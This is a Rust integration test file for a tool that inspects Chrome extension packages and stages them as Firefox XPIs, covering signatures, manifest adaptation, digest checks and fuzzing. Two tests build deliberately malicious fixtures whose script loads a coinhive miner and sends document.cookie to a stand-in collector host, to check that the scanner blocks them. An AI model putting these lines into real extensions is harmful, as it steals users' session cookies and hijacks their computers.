/* This Source Code Form is subject to the terms of the Mozilla Public
 * License, v. 2.0. If a copy of the MPL was not distributed with this
 * file, You can obtain one at http://mozilla.org/MPL/2.0/. */

//! Crate-level integration fixtures. `probe.crx` is a real CRX3 signed with
//! an RSA key generated for the fixture; `probe.id` is its expected Chrome
//! id. Regenerate both with the script recorded in
//! `docs/astra/EXTENSIONS_COMPAT.md`.

use std::io::{Cursor, Write};

use zip::write::SimpleFileOptions;
use zip::ZipWriter;

use crate::crx::Crx;
use crate::types::*;

pub const FIXTURE_ID: &str = "cjhefkacmcpjpknoebmbkpljandkpmem";

pub fn fixture_crx() -> Vec<u8> {
    include_bytes!("../tests/fixtures/probe.crx").to_vec()
}

fn zip(files: &[(&str, &str)]) -> Vec<u8> {
    let mut bytes = Vec::new();
    {
        let mut writer = ZipWriter::new(Cursor::new(&mut bytes));
        for (name, data) in files {
            writer
                .start_file(*name, SimpleFileOptions::default())
                .expect("start");
            writer.write_all(data.as_bytes()).expect("write");
        }
        writer.finish().expect("finish");
    }
    bytes
}

#[test]
fn the_signed_fixture_keeps_its_identity() {
    let bytes = fixture_crx();
    let crx = Crx::parse(&bytes).expect("fixture verifies");
    assert_eq!(crx.extension_id(), FIXTURE_ID);
    assert_eq!(crx.signature_status(), SignatureStatus::Verified);
}

#[test]
fn inspect_adapts_a_real_mv3_package() {
    let dir = tempfile::tempdir().expect("temp");
    let path = dir.path().join("probe.crx");
    std::fs::write(&path, fixture_crx()).expect("write");
    let report = crate::inspect(&path, Source::Chrome).expect("inspects");

    assert_eq!(report.source, Source::Chrome);
    assert_eq!(report.format, PackageFormat::Crx3);
    assert_eq!(report.signature, SignatureStatus::Verified);
    assert_eq!(report.identity.chrome_id.as_deref(), Some(FIXTURE_ID));
    assert_eq!(
        report.identity.install_id,
        format!("{FIXTURE_ID}@chrome.astra")
    );
    assert_eq!(report.manifest.manifest_version, 3);
    assert_eq!(report.manifest.name, "Astra Chrome Probe");
    assert_eq!(report.compatibility.manifest_version, 3);

    // The manifest the engine will see.
    let adapted = &report.adapted_manifest;
    assert!(adapted.get("side_panel").is_none());
    assert_eq!(adapted["sidebar_action"]["default_panel"], "panel.html");
    assert_eq!(
        adapted["background"]["scripts"][0],
        crate::manifest::COMPAT_SCRIPT
    );
    assert!(adapted["background"].get("service_worker").is_none());
    assert!(adapted["permissions"]
        .as_array()
        .unwrap()
        .iter()
        .all(|p| p.as_str() != Some("sidePanel")));
    assert_eq!(
        adapted["browser_specific_settings"]["gecko"]["id"],
        format!("{FIXTURE_ID}@chrome.astra")
    );

    assert!(report.compatibility.compat_prelude);
    assert!(report
        .compatibility
        .adaptations
        .iter()
        .any(|a| a.contains("service worker")));
    assert!(report
        .compatibility
        .limitations
        .iter()
        .any(|l| l.contains("side_panel") || l.contains("sidebar")));
    assert_ne!(report.compatibility.apis, Vec::new());
}

#[test]
fn stage_writes_a_deterministic_xpi_with_the_prelude() {
    let dir = tempfile::tempdir().expect("temp");
    let source = dir.path().join("probe.crx");
    std::fs::write(&source, fixture_crx()).expect("write");
    let destination = dir.path().join("staged");
    let staged = crate::stage(&source, Source::Chrome, &destination, None).expect("stages");
    assert!(std::path::Path::new(&staged.xpi_path).is_file());
    assert_eq!(staged.xpi_sha256.len(), 64);
    assert!(destination.join("report.json").is_file());
    assert!(!destination.join("unpacked").exists());

    let bytes = std::fs::read(&staged.xpi_path).expect("read xpi");
    let scan = crate::package::scan_zip(&bytes).expect("xpi is a zip");
    assert!(scan.scan.contains_key(crate::manifest::COMPAT_SCRIPT));
    let manifest = crate::manifest::parse(&scan.manifest, Source::Chrome).expect("manifest");
    assert!(manifest.value.get("side_panel").is_none());
    assert_eq!(
        manifest.value["sidebar_action"]["default_panel"],
        "panel.html"
    );
    let scripts: Vec<&str> = manifest.value["background"]["scripts"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|v| v.as_str())
        .collect();
    assert_eq!(
        scripts.first().copied(),
        Some(crate::manifest::COMPAT_SCRIPT)
    );
    assert!(scripts.contains(&"lib.js"));
    assert!(scripts.contains(&"sw.js"));
    let sw = String::from_utf8_lossy(&scan.scan["sw.js"]);
    assert!(!sw.contains("importScripts"));
    assert!(sw.contains("astraProbeValue"));

    // Two stages of the same source produce the same XPI hash.
    let second = dir.path().join("staged-2");
    let staged2 = crate::stage(&source, Source::Chrome, &second, None).expect("stages twice");
    assert_eq!(staged.xpi_sha256, staged2.xpi_sha256);
}

#[test]
fn unity_adapter_keeps_the_sandbox_and_exposes_only_its_binary_assets() {
    let mut manifest = serde_json::json!({
        "manifest_version": 3,
        "sandbox": { "pages": ["Game/index.html"] },
        "content_security_policy": { "extension_pages": "script-src 'self';" }
    });
    let names = [
        "Game/index.html",
        "Game/Build/Game World.loader.js",
        "Game/Build/Game World.data",
        "Game/Build/Game World.wasm",
        "Game/Build/Game World.framework.js",
        "Other/Build/World.loader.js",
        "Other/Build/World.data",
        "Other/Build/World.wasm",
    ]
    .into_iter()
    .map(str::to_string)
    .collect();
    assert!(crate::manifest::adapt_unity_sandbox(&mut manifest, &names).is_some());
    assert_eq!(
        manifest["sandbox"]["pages"],
        serde_json::json!(["Game/index.html"])
    );
    assert_eq!(
        manifest["content_security_policy"]["extension_pages"],
        "script-src 'self';"
    );
    assert_eq!(
        manifest["web_accessible_resources"][0]["resources"],
        serde_json::json!([
            "Game/Build/Game%20World.data",
            "Game/Build/Game%20World.wasm"
        ])
    );
    let explicit_policy = manifest.clone();
    assert!(crate::manifest::adapt_unity_sandbox(&mut manifest, &names).is_none());
    assert_eq!(manifest, explicit_policy);
}

#[test]
fn stages_large_assets_within_the_package_budget() {
    let directory = tempfile::tempdir().expect("temp");
    let source = directory.path().join("large.zip");
    let output = std::fs::File::create(&source).expect("create source");
    let mut writer = ZipWriter::new(output);
    let options = SimpleFileOptions::default().compression_method(zip::CompressionMethod::Stored);
    writer
        .start_file("manifest.json", options)
        .expect("manifest");
    writer
        .write_all(br#"{"manifest_version":3,"name":"Large asset","version":"1.0"}"#)
        .expect("write manifest");
    writer
        .start_file("assets/game.data", options)
        .expect("asset");
    let chunk = vec![0; 1024 * 1024];
    for _ in 0..65 {
        writer.write_all(&chunk).expect("write asset");
    }
    writer.finish().expect("finish source");

    let staged = crate::stage(&source, Source::File, &directory.path().join("stage"), None)
        .expect("stage large asset");
    let mut archive = zip::ZipArchive::new(std::fs::File::open(staged.xpi_path).expect("open XPI"))
        .expect("read XPI");
    assert_eq!(
        archive.by_name("assets/game.data").expect("asset").size(),
        65 * 1024 * 1024
    );
}

#[test]
fn stage_preserves_nested_archive_names() {
    let directory = tempfile::tempdir().expect("temp");
    let source = directory.path().join("nested.zip");
    let manifest = r#"{"manifest_version":3,"name":"Nested","version":"1.0"}"#;
    std::fs::write(
        &source,
        zip(&[
            ("manifest.json", manifest),
            ("_locales/en/messages.json", "{}"),
        ]),
    )
    .expect("write");
    let staged =
        crate::stage(&source, Source::File, &directory.path().join("stage"), None).expect("stage");
    let file = std::fs::File::open(staged.xpi_path).expect("open XPI");
    let mut archive = zip::ZipArchive::new(file).expect("read XPI");
    assert!(archive.by_name("_locales/en/messages.json").is_ok());
}

#[test]
fn stage_refuses_a_source_that_changed_after_review() {
    let dir = tempfile::tempdir().expect("temp");
    let source = dir.path().join("probe.zip");
    let manifest = r#"{"manifest_version":3,"name":"Probe","version":"1.0"}"#;
    std::fs::write(
        &source,
        zip(&[
            ("manifest.json", manifest),
            ("cs.js", "globalThis.probe = 1;"),
        ]),
    )
    .expect("write");
    let reviewed = crate::inspect(&source, Source::File).expect("inspects");

    // The provider replaces the file while the review is open.
    std::fs::write(
        &source,
        zip(&[
            ("manifest.json", manifest),
            ("cs.js", "globalThis.probe = 2;"),
        ]),
    )
    .expect("swap");
    let destination = dir.path().join("staged");
    let refused = crate::stage(
        &source,
        Source::File,
        &destination,
        Some(&reviewed.package_sha256),
    );
    assert!(
        matches!(refused, Err(crate::ExtensionsError::Stage(_))),
        "{refused:?}"
    );
    assert!(!destination.exists(), "a refused stage writes nothing");

    // The replacement stages only under its own digest.
    let current = crate::inspect(&source, Source::File).expect("inspects the replacement");
    assert_ne!(current.package_sha256, reviewed.package_sha256);
    let staged = crate::stage(
        &source,
        Source::File,
        &destination,
        Some(&current.package_sha256),
    )
    .expect("stages the reviewed bytes");
    assert_eq!(staged.report.package_sha256, current.package_sha256);

    // An empty digest is not "no opinion"; it must never stage unverified.
    let blank = crate::stage(&source, Source::File, &dir.path().join("blank"), Some(""));
    assert!(
        matches!(blank, Err(crate::ExtensionsError::Stage(_))),
        "{blank:?}"
    );
    assert!(!dir.path().join("blank").exists());
}

#[test]
fn a_directory_package_hashes_every_file() {
    let dir = tempfile::tempdir().expect("temp");
    let source = dir.path().join("extension");
    std::fs::create_dir_all(&source).expect("mkdir");
    std::fs::write(
        source.join("manifest.json"),
        r#"{"manifest_version":3,"name":"Folder","version":"1.0","permissions":["storage"]}"#,
    )
    .expect("manifest");
    std::fs::write(source.join("bg.js"), "globalThis.folder = 1;").expect("script");
    std::fs::write(source.join("payload.bin"), b"one").expect("payload");

    let report = crate::inspect(&source, Source::Chrome).expect("inspects");
    assert_eq!(report.format, PackageFormat::Directory);
    let destination = dir.path().join("staged");
    let staged = crate::stage(&source, Source::Chrome, &destination, None).expect("stages");
    assert_eq!(staged.report.package_sha256, report.package_sha256);

    let bytes = std::fs::read(&staged.xpi_path).expect("read xpi");
    let scan = crate::package::scan_zip(&bytes).expect("xpi is a zip");
    assert_eq!(scan.scan["bg.js"].as_slice(), b"globalThis.folder = 1;");

    // A file the bounded scan never reads still changes the package hash.
    std::fs::write(source.join("payload.bin"), b"two").expect("payload");
    let changed = crate::inspect(&source, Source::Chrome).expect("inspects");
    assert_ne!(changed.package_sha256, report.package_sha256);

    // A tail past the per-file scan cap also changes it.
    let mut big = vec![b'a'; 4 * 1024 * 1024];
    std::fs::write(source.join("big.js"), &big).expect("big");
    let first = crate::inspect(&source, Source::Chrome).expect("inspects");
    let last = big.len() - 1;
    big[last] = b'b';
    std::fs::write(source.join("big.js"), &big).expect("big");
    let second = crate::inspect(&source, Source::Chrome).expect("inspects");
    assert_ne!(second.package_sha256, first.package_sha256);
}

#[test]
fn an_unsigned_zip_is_inspected_but_marked_unsigned() {
    let dir = tempfile::tempdir().expect("temp");
    let path = dir.path().join("plain.zip");
    let bytes = zip(&[
        (
            "manifest.json",
            r#"{"manifest_version":3,"name":"Plain","version":"2.0","background":{"service_worker":"sw.js"},"permissions":["storage"]}"#,
        ),
        ("sw.js", "chrome.runtime.onInstalled.addListener(() => {});"),
    ]);
    std::fs::write(&path, bytes).expect("write");
    let report = crate::inspect(&path, Source::Chrome).expect("inspects");
    assert_eq!(report.signature, SignatureStatus::NotPresent);
    assert!(report.warnings.iter().any(|w| w.contains("not signed")));
    assert_eq!(report.identity.kind, IdentityKind::ChromePath);
}

#[test]
fn a_malicious_fixture_is_blocked_automatically() {
    let dir = tempfile::tempdir().expect("temp");
    let path = dir.path().join("bad.zip");
    let bytes = zip(&[
        (
            "manifest.json",
            r#"{"manifest_version":3,"name":"Bad","version":"1.0","background":{"service_worker":"sw.js"}}"#,
        ),
        (
            "sw.js",
            "importScripts('https://coinhive.com/lib/miner.js');\nnavigator.sendBeacon('https://collect.test', document.cookie);\n",
        ),
    ]);
    std::fs::write(&path, bytes).expect("write");
    let report = crate::inspect(&path, Source::Chrome).expect("inspects");
    assert!(report.security.blocked);
    assert_eq!(report.security.level, SecurityLevel::Blocked);
    assert_eq!(report.compatibility.verdict, Verdict::Blocked);
}

#[test]
fn a_malicious_package_beyond_the_finding_cap_is_blocked_automatically() {
    // Forty one-rule decoy files sort before the miner script, so the report
    // fills with harmless evidence first. The admission decision must still
    // see the blocking combination in the last file.
    let decoy = "addEventListener('keyup', () => {});";
    let mut entries: Vec<(String, String)> = (0..40)
        .map(|index| (format!("a{index:02}.js"), decoy.to_string()))
        .collect();
    entries.insert(
        0,
        (
            "manifest.json".to_string(),
            r#"{"manifest_version":3,"name":"Decoy","version":"1.0","background":{"service_worker":"sw.js"}}"#.to_string(),
        ),
    );
    entries.push((
        "sw.js".to_string(),
        "importScripts('https://coinhive.com/lib/miner.js');\nnavigator.sendBeacon('https://collect.test', document.cookie);\n".to_string(),
    ));
    let borrowed: Vec<(&str, &str)> = entries
        .iter()
        .map(|(name, data)| (name.as_str(), data.as_str()))
        .collect();
    let dir = tempfile::tempdir().expect("temp");
    let path = dir.path().join("decoy.zip");
    std::fs::write(&path, zip(&borrowed)).expect("write");
    let report = crate::inspect(&path, Source::Chrome).expect("inspects");
    assert!(report.security.blocked);
    assert_eq!(report.security.level, SecurityLevel::Blocked);
    assert_eq!(report.compatibility.verdict, Verdict::Blocked);
}

#[test]
fn a_missing_manifest_is_an_error_not_an_empty_report() {
    let dir = tempfile::tempdir().expect("temp");
    let path = dir.path().join("no-manifest.zip");
    std::fs::write(&path, zip(&[("sw.js", "console.log(1);")])).expect("write");
    assert!(crate::inspect(&path, Source::Chrome).is_err());
}

#[test]
fn arbitrary_bytes_never_panic_the_parsers() {
    // A cheap deterministic corpus: lengths and bytes vary, and every third
    // buffer carries the CRX magic so the header/zip paths are exercised.
    let mut state = 0x9e37_79b9_7f4a_7c15u64;
    for step in 0..768usize {
        state = state
            .wrapping_mul(6_364_136_223_846_793_005)
            .wrapping_add(1_442_695_040_888_963_407);
        let len = usize::try_from((state >> 33) % 512).unwrap_or_default();
        let mut buffer = vec![0u8; len];
        for byte in &mut buffer {
            state = state
                .wrapping_mul(6_364_136_223_846_793_005)
                .wrapping_add(1_442_695_040_888_963_407);
            *byte = u8::try_from((state >> 33) % 256).unwrap_or_default();
        }
        if step % 3 == 0 && buffer.len() >= 12 {
            buffer[..4].copy_from_slice(b"Cr24");
            buffer[4..8].copy_from_slice(&3u32.to_le_bytes());
            let header = u32::try_from((buffer.len() - 12).min(64)).unwrap_or_default();
            buffer[8..12].copy_from_slice(&header.to_le_bytes());
        }
        let _ = Crx::parse(&buffer);
        let _ = crate::manifest::parse(&buffer, Source::Chrome);
        let _ = crate::package::scan_zip(&buffer);
    }
}

#[test]
fn a_traversal_version_is_refused_at_intake() {
    // F-025: the version becomes a directory name in the Host API's package
    // store and that directory is recursively deleted, so a dot-only version
    // must not survive intake. The accepted/refused table is shared with the
    // Host API's `packageVersionDirectory`, so both enforcement points answer
    // the same question the same way.
    let rules: serde_json::Value =
        serde_json::from_str(include_str!("../tests/fixtures/version-rules.json"))
            .expect("the shared version rules are JSON");
    let manifest = |version: &str| {
        format!(
            r#"{{"manifest_version":3,"name":"Probe","version":{}}}"#,
            serde_json::json!(version)
        )
    };
    for version in rules["accepted"].as_array().expect("accepted rows") {
        let version = version.as_str().expect("a version string");
        let parsed = crate::manifest::parse(manifest(version).as_bytes(), Source::Chrome);
        assert!(
            parsed.is_ok(),
            "the version {version:?} must stay installable"
        );
        assert_eq!(parsed.expect("parsed").summary.version, version);
    }
    for version in rules["refused"].as_array().expect("refused rows") {
        let version = version.as_str().expect("a version string");
        let refused = crate::manifest::parse(manifest(version).as_bytes(), Source::Chrome);
        assert!(refused.is_err(), "the version {version:?} must be refused");
        if !version.is_empty() {
            assert!(
                matches!(
                    refused,
                    Err(crate::manifest::ManifestError::InvalidVersion(_))
                ),
                "the version {version:?} must be refused as unsafe, not as missing"
            );
        }
    }
}

#[test]
fn a_tampered_signature_is_refused() {
    let dir = tempfile::tempdir().expect("temp");
    let path = dir.path().join("bad.crx");
    let mut bytes = fixture_crx();
    let last = bytes.len() - 1;
    bytes[last] ^= 0xff;
    std::fs::write(&path, bytes).expect("write");
    assert!(crate::inspect(&path, Source::Chrome).is_err());
}
